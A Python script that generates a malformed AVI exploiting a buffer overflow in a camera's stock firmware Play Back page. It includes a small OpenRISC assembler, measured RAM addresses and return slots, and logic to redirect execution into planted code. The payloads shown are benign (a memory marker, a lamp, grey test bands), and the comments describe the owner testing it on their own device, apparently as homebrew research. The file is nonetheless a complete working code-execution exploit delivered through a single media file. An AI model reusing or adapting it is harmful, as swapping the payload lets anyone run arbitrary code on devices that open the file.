#!/usr/bin/env python3
"""Build the code-launch AVI of ../video-codelaunch.md.

    python3 mkcodelaunch.py OUT.avi [--marker | --lamp] [--on-play]

A single malformed AVI that, played in the stock firmware's Play Back page, overruns the first
frame buffer, redirects a saved return address, and runs our own OpenRISC code in RAM.  By default
the planted code paints six grey bands on the LCD (a synthetic test pattern the stock firmware
never draws); --marker only writes 0xdeadbeef to 0x023a0000 and spins (the minimal proof our
code ran); --lamp lights the lamp (PB0) through the stock GPIO helpers.  All three mask interrupts
(SPR 0x18) and feed the watchdog while spinning.  No third-party modules.

On a card the file must be VIDEO/MOV00001.AVI (MOV and five digits).

The --marker build RAN ON THE CAMERA (owner, 2026-12-23): it froze the Play Back menu for a
minute or two without rebooting -- RAM code execution through a single file.  So the three magic
numbers (FRAME_BUFFER, CODE_ADDR, RETURN_SLOT) transfer from emu unchanged.  The band-draw
(the compositor sequence) does NOT transfer -- the draw build rebooted the camera.  See the
write-up and ../CAMERA-TESTS.md (V3) before any camera run.
"""
import struct
import sys

# --- RAM layout, as the stock player uses it in emu -----------------------------------------
FRAME_BUFFER = 0x02151e00   # first video frame buffer (../video-parser.md, finding 1)
PAYLOAD_AT   = 0x02151e08   # where the '00dc' chunk data actually lands (buffer + 8)
RAM_END      = 0x02400000   # DDR end; writes past here are dropped
CODE_ADDR = 0x02152000 # where we plant our code (low in the buffer, never a return slot)
RETURN_SLOT    = 0x023ffeac # saved-r9 slot read on PAGE OPEN (frame 0 preview); measured
RETURN_SLOT_PLAY = 0x023fff14 # saved-r9 slot read while PLAYING frame ON_PLAY_FRAME (measured for FILLER_JPEG)
ON_PLAY_FRAME  = 2          # even frame -> buffer A at FRAME_BUFFER, so the same CODE_ADDR/layout as frame 0


# --- tiny OpenRISC assembler (little-endian words, NO branch delay slots) -----------------------
class Asm:
    def __init__(s):
        s.ins, s.lab = [], {}

    def label(s, n):
        s.lab[n] = len(s.ins) * 4

    def _e(s, f):
        s.ins.append(f)

    def movhi(s, d, i):     s._e(lambda pc: (6 << 26) | (d << 21) | (i & 0xffff))
    def ori(s, d, a, i):    s._e(lambda pc: (0x2a << 26) | (d << 21) | (a << 16) | (i & 0xffff))
    def and_(s, d, a, b):   s._e(lambda pc: (0x38 << 26) | (d << 21) | (a << 16) | (b << 11) | 3)
    def addi(s, d, a, i):   s._e(lambda pc: (0x27 << 26) | (d << 21) | (a << 16) | (i & 0xffff))
    def sw(s, off, a, b):   s._e(lambda pc: (0x35 << 26) | (((off & 0xffff) >> 11 & 0x1f) << 21) | (a << 16) | (b << 11) | (off & 0x7ff))
    def sfltu(s, a, b):     s._e(lambda pc: (0x39 << 26) | (4 << 21) | (a << 16) | (b << 11))
    def bf(s, n):           s._e(lambda pc: (4 << 26) | (((s.lab[n] - pc) >> 2) & ((1 << 26) - 1)))
    def j(s, n):            s._e(lambda pc: (0 << 26) | (((s.lab[n] - pc) >> 2) & ((1 << 26) - 1)))
    def jabs(s, a):         s._e(lambda pc: (0 << 26) | (((a - (CODE_ADDR + pc)) >> 2) & ((1 << 26) - 1)))
    def nop(s):             s._e(lambda pc: 0x15000000)
    def mfspr(s, d, a, k):  s._e(lambda pc: (0x2d << 26) | (d << 21) | (a << 16) | (k & 0xffff))
    def mtspr(s, a, b, k):  s._e(lambda pc: (0x30 << 26) | (((k >> 11) & 0x1f) << 21) | (a << 16) | (b << 11) | (k & 0x7ff))

    def li(s, d, v):        # load a 32-bit constant
        s.movhi(d, (v >> 16) & 0xffff)
        if v & 0xffff:
            s.ori(d, d, v & 0xffff)

    def bytes(s):
        return b''.join(struct.pack('<I', f(i * 4) & 0xffffffff) for i, f in enumerate(s.ins))


def _ints_off(s):
    # status/enable register is 0x18 on this chip (re/interrupts.md, measured), NOT 0x11.
    # Clear bits 1,2 (TEE|IEE = ~6): mask both interrupt vectors so nothing else runs while we spin.
    s.mfspr(3, 0, 0x18); s.li(4, 0xfffffff9); s.and_(3, 3, 4); s.mtspr(0, 3, 0x18)


def _marker(s):
    s.li(1, 0x02300000)                               # clean SP, well inside RAM
    s.li(3, 0x023a0000); s.li(4, 0xdeadbeef); s.sw(0, 3, 4)   # *0x023a0000 = 0xdeadbeef


def _fill(s, dst, end, val):
    s.li(10, dst); s.li(11, end); s.li(12, val)
    s.label(f'f{dst:x}')
    s.sw(0, 10, 12); s.addi(10, 10, 4); s.sfltu(10, 11); s.bf(f'f{dst:x}')


def _spr(s, spr, val):
    s.ori(13, 0, spr); s.li(14, val); s.mtspr(13, 14, 0)


def _call(s, func):
    # Call a stock-firmware routine: set r9 (return address) to the instruction right after the
    # jump, then jump.  OpenRISC here has no delay slot, and the callee returns with l.jr r9.
    ret = CODE_ADDR + (len(s.ins) + 3) * 4        # after movhi, ori, jabs
    s.movhi(9, (ret >> 16) & 0xffff); s.ori(9, 9, ret & 0xffff); s.jabs(func)


def payload(draw=True, lamp=False):
    """The OpenRISC code we run after the redirect.  Returns raw bytes placed at CODE_ADDR."""
    s = Asm()
    _ints_off(s)
    _marker(s)
    if lamp:
        # Visible proof: light the lamp (PB0, active high) through the stock GPIO helpers, with
        # mask 0x01 so only pin 0 is touched -- never the printer pins PB5/PB6 on the same bank.
        s.li(3, 1); s.li(4, 1); s.li(5, 0); s.li(6, 0); _call(s, 0x0203300c)   # configure PB0 output
        s.li(3, 1); s.li(4, 1); s.li(5, 1); _call(s, 0x02033238)               # drive PB0 high
    elif draw:
        # NV21 luma plane 0x02094a00 (240 x 320): six grey bands, 12800 bytes each.
        base = 0x02094a00
        for i, g in enumerate((0xff, 0xd0, 0xa0, 0x70, 0x40, 0x18)):
            _fill(s, base + i * 12800, base + (i + 1) * 12800, (g << 24) | (g << 16) | (g << 8) | g)
        _fill(s, 0x020a7600, 0x020b0c00, 0x80808080)       # chroma plane, neutral grey
        # programme the compositor read-out and fire one composite
        for spr, val in ((0xc810, 0x013f00ef), (0xc828, 0x02094a00), (0xc82c, 0x3c),
                         (0xc830, 0x020a7600), (0xc834, 0x3c), (0xc818, 0x00052081),
                         (0xc804, 7), (0xc808, 1), (0xc80c, 1), (0xa854, 0x000257ff), (0xc800, 1)):
            _spr(s, spr, val)
        s.ori(3, 0, 2); s.ori(4, 0, 0xa800); s.mtspr(4, 3, 0)   # SPR 0xa800 = 2 : start readout
    # Watchdog-safe spin: feed the watchdog every iteration with the stock's own write
    # (SPR 0x880c = 0x00050000|selector; selector 5, the stock default). A bare spin lets the
    # 7 s watchdog reset the camera even after our code takes control (re/interrupts.md, watchdog.c).
    s.label('spin')
    _spr(s, 0x880c, 0x00050005)
    s.j('spin'); s.nop()
    return s.bytes()


# --- AVI container (no Pillow: the later frames never decode, frame 0 fires first) --------------
W, H, FRAMES = 320, 240, 30


def _chunk(tag, body):
    return tag + struct.pack('<I', len(body)) + body + b'\0' * (len(body) & 1)


def _list(tag, body):
    return _chunk(b'LIST', tag + body)


def _stream(video):
    if video:
        h = b'vidsMJPG' + struct.pack('<IHH8I4h', 0, 0, 0, 0, 1, 10, 0, FRAMES, 65536, 0, 0, 0, 0, W, H)
        f = struct.pack('<IiiHH4sIiiII', 40, W, H, 1, 24, b'MJPG', W * H * 3, 0, 0, 0, 0)
    else:
        h = b'auds\0\0\0\0' + struct.pack('<IHH8I4h', 0, 0, 0, 0, 2, 16000, 0, FRAMES * 800, 8192, 0, 2, 0, 0, 0, 0)
        f = struct.pack('<HHIIHH', 1, 1, 8000, 16000, 2, 16)
    return _list(b'strl', _chunk(b'strh', h) + _chunk(b'strf', f))


def avi(frame0):
    """frame0: the full first-frame data (oversized).  Later frames are 1-byte dummies."""
    frames = [frame0] + [b'A' for _ in range(1, FRAMES)]
    snd = bytes(1600)
    head = struct.pack('<14I', 100000, 0, 0, 0x10, FRAMES, 0, 2, 65536, W, H, 0, 0, 0, 0)
    hdr = _list(b'hdrl', _chunk(b'avih', head) + _stream(True) + _stream(False))
    body, idx = b'', b''
    for i in range(FRAMES):
        for tag, data in ((b'00dc', frames[i]), (b'01wb', snd)):
            idx += tag + struct.pack('<III', 0x10, 4 + len(body), len(data))
            body += _chunk(tag, data)
    rest = hdr + _list(b'movi', body) + _chunk(b'idx1', idx)
    return b'RIFF' + struct.pack('<I', len(rest) + 4) + b'AVI ' + rest


def code_frame(draw=True, lamp=False, return_slot=None):
    """The oversized first frame: a self-addressing fill with our code planted and one slot bent.

    Each 4-byte word holds its own landing address ("cookie").  Because every word is then a valid
    RAM pointer, the SD-completion interrupt that fires during the giant copy restores legal
    registers and its handler survives -- a uniform fill of a single constant does not.  We then
    overwrite just the slot the surviving return path reads (RETURN_SLOT) with CODE_ADDR, and
    drop our code at CODE_ADDR (a low address that is never itself a return slot).
    """
    n = (RAM_END - FRAME_BUFFER - 8) // 4
    words = [PAYLOAD_AT + 4 * k for k in range(n)]        # cookie = each word's own address

    def off(addr):
        return (addr - PAYLOAD_AT) // 4

    code = payload(draw, lamp)
    code += b'\0' * ((-len(code)) % 4)
    for i in range(len(code) // 4):
        words[off(CODE_ADDR) + i] = struct.unpack('<I', code[4 * i:4 * i + 4])[0]
    slot = RETURN_SLOT if return_slot is None else return_slot
    words[off(slot)] = CODE_ADDR                     # bend the redirected return to our code
    return b''.join(struct.pack('<I', w & 0xffffffff) for w in words)



# --- trigger on PLAY instead of on page open --------------------------------------------------
# Opening the Play Back page reads only frame 0 (a preview); playing then streams later frames,
# double-buffered (even frame -> buffer A 0x02151e00, odd -> buffer B 0x021d1e00).  Put the blob on
# an even frame >= 2 so it lands in buffer A with the same layout as the frame-0 build, and surround
# it with a valid filler JPEG so the preview and the earlier frame decode cleanly.  Measured in emu.
import base64 as _base64
FILLER_JPEG = _base64.b64decode("".join("""
/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAoHBwgHBgoICAgLCgoLDhgQDg0NDh0VFhEYIx8lJCIfIiEmKzcvJik0KSEiMEExNDk7
Pj4+JS5ESUM8SDc9Pjv/2wBDAQoLCw4NDhwQEBw7KCIoOzs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7
Ozs7Ozs7Ozv/wAARCADwAUADASIAAhEBAxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcICQoL/8QAtRAAAgEDAwIEAwUF
BAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS0fAkM2JyggkKFhcYGRolJicoKSo0NTY3ODk6Q0RFRkdISUpTVFVW
V1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi
4+Tl5ufo6erx8vP09fb3+Pn6/8QAHwEAAwEBAQEBAQEBAQAAAAAAAAECAwQFBgcICQoL/8QAtREAAgECBAQDBAcFBAQAAQJ3AAEC
AxEEBSExBhJBUQdhcRMiMoEIFEKRobHBCSMzUvAVYnLRChYkNOEl8RcYGRomJygpKjU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVm
Z2hpanN0dXZ3eHl6goOEhYaHiImKkpOUlZaXmJmaoqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4uPk5ebn6Onq
8vP09fb3+Pn6/9oADAMBAAIRAxEAPwDiqKKK+sPNCiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAK
KKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKA
CiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiii
gAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKvf2b/02/wDHf/r0f2b/ANNv/Hf/AK9ed/amE/n/AAf+
R6/9iZh/z7/GP+ZRoq9/Zv8A02/8d/8Ar0f2b/02/wDHf/r0f2phP5/wf+Qf2JmH/Pv8Y/5lGir39m/9Nv8Ax3/69H9m/wDTb/x3
/wCvR/amE/n/AAf+Qf2JmH/Pv8Y/5lGir39m/wDTb/x3/wCvUVxafZ4w+/dk4xjFXTzDDVJKEZavyf8AkZ1cpxtGDqThZLzX+ZWo
ooruPMCiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKANyiiivzk/Xgooo
oAKKKKACquo/8e6/7/8AQ1aqrqP/AB7r/v8A9DXbl/8AvUPU83Nf9yqehm0UUV9yfmYUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAU
UUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQBuUUUV+cn68FFFFABRRRQAVV1H/j3X/f8A6GrVVdR/491/3/6Gu3L/
APeoep5ua/7lU9DNooor7k/MwooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKAC
iiigDcooor85P14KKKKACiiigAqrqP8Ax7r/AL/9DVqquo/8e6/7/wDQ125f/vUPU83Nf9yqehm0UUV9yfmYUUUUAFFFFABRRRQA
UUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQBuUUUV+cn68FFFFABRRRQAVV1H/j3X/f/AKGr
VVdR/wCPdf8Af/oa7cv/AN6h6nm5r/uVT0M2iiivuT8zCiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAoo
ooAKKKKACiiigAooooAKKKKANyiiivzk/XgooooAKKKKACquo/8AHuv+/wD0NWqq6j/x7r/v/wBDXbl/+9Q9Tzc1/wByqehm0UUV
9yfmYUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQBuUUUV+cn68FFFFA
BRRRQAVV1H/j3X/f/oatVV1H/j3X/f8A6Gu3L/8Aeoep5ua/7lU9DNooor7k/MwooooAKKKKACiiigAooooAKKKKACiiigAooooA
KKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigCTz5v+er/99Gjz5v8Anq//AH0ajorP2VP+Vfca+3rfzP72SefN/wA9X/76
NHnzf89X/wC+jUdFHsqf8q+4Pb1v5n97JPPm/wCer/8AfRo8+b/nq/8A30ajoo9lT/lX3B7et/M/vZJ583/PV/8Avo01pJHGGdmH
oTmm0UKnBO6SE61SSs5P7wooorQzCiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAoo
ooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAK
KKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKA
CiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiii
gAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAoo
ooAKKKKACiiigAooooAKKKKACiiigAooooA//9k=
""".split()))   # a valid 320x240 baseline JPEG; content does not matter, only that it decodes


def _load_mkavi():
    import importlib.util as _u, pathlib as _p
    s = _u.spec_from_file_location('mkavi', _p.Path(__file__).resolve().parent / 'mkavi.py')
    m = _u.module_from_spec(s); s.loader.exec_module(m); return m


def avi_on_play(blob, payload_index=ON_PLAY_FRAME):
    """Wrap `blob` as frame `payload_index` of a playable MJPEG AVI (filler JPEG elsewhere), so the
    overflow fires when the clip is PLAYED, not when the page opens.  `blob` must be built with
    return_slot=RETURN_SLOT_PLAY.  Reuses mkavi.avi (the proven multi-frame assembler)."""
    assert payload_index >= 2 and payload_index % 2 == 0, "payload frame must be even and >= 2 (buffer A)"
    mkavi = _load_mkavi()
    frames = [FILLER_JPEG] * mkavi.FRAMES
    frames[payload_index] = blob
    return mkavi.avi(frames, [bytes(1600)] * mkavi.FRAMES)


if __name__ == '__main__':
    args = [a for a in sys.argv[1:] if not a.startswith('-')]
    lamp = '--lamp' in sys.argv[1:]
    draw = not lamp and '--marker' not in sys.argv[1:]
    if not args:
        sys.exit(__doc__)
    on_play = '--on-play' in sys.argv[1:]
    if on_play:
        data = avi_on_play(code_frame(draw, lamp, return_slot=RETURN_SLOT_PLAY))
        slot, when = RETURN_SLOT_PLAY, f'on play (frame {ON_PLAY_FRAME})'
    else:
        data = avi(code_frame(draw, lamp))
        slot, when = RETURN_SLOT, 'on page open (frame 0)'
    open(args[0], 'wb').write(data)
    kind = 'light the lamp (PB0)' if lamp else 'draw six grey bands' if draw else 'marker only'
    print(f"wrote {args[0]} ({kind}); {when}; code at {CODE_ADDR:#x}, return slot {slot:#x}")
